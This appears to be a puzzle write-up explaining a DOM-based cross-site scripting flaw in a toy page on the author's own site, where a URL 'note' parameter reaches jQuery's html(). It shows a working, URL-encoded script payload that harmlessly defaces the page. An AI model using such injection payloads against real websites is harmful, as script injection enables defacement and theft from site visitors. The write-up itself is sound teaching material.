Observe the [script](https://github.com/twlinux/delet_this/blob/d1b6bae7b4ac5eb7d057e45d6fac7c693b8e2269/index.html#L35-L40). DOM is being changed using the jQuery method `html()`, which introduces an injection vulnerability. We need to pass malicious code into the variable `note`. After a bit of Googling, you would have found out that `document.location.search` refers to the URL parameter queries. This is apparent if you've noticed the unusually long link that was originally provided on the post...

![screenshot](https://github.com/twlinux/delet_this/blob/master/screenshot.png?raw=true)

We can inject code by modifying what comes after `?note=` in the URL. But what we send must be [encoded](https://meyerweb.com/eric/tools/dencoder/) first...

```javascript
document.getElementById('page-title').innerText = 'you are a beautiful person';
document.getElementById('keyword').innerText = 'well ok';
document.getElementsByTagName('img')[1].src = 'https://twlinux.github.io/img/penguins/smol.jpg';
```

Actually, we know this site uses jQuery.

```html
<script type="text/javascript" src="https://code.jquery.com/jquery-3.3.1.slim.min.js"></script>
```

Our payload can be written simpler.

```javascript
$('#page-title').text('you are a beautiful person');
$('#keyword').text('well ok');
$('img:eq(1)').attr('src', 'https://twlinux.github.io/img/penguins/smol.jpg');
```

Minify the script, put it between `<script>...</script>` tags, then append it to the URL.

```
https://twlinux.github.io/delet_this?note=%3Cscript%3E%24(%22%23page-title%22).text(%22you%20are%20a%20beautiful%20person%22)%2C%24(%22%23keyword%22).text(%22well%20ok%22)%2C%24(%22img%3Aeq(1)%22).attr(%22src%22%2C%22https%3A%2F%2Ftwlinux.github.io%2Fimg%2Fpenguins%2Fsmol.jpg%22)%3B%3C%2Fscript%3E
```
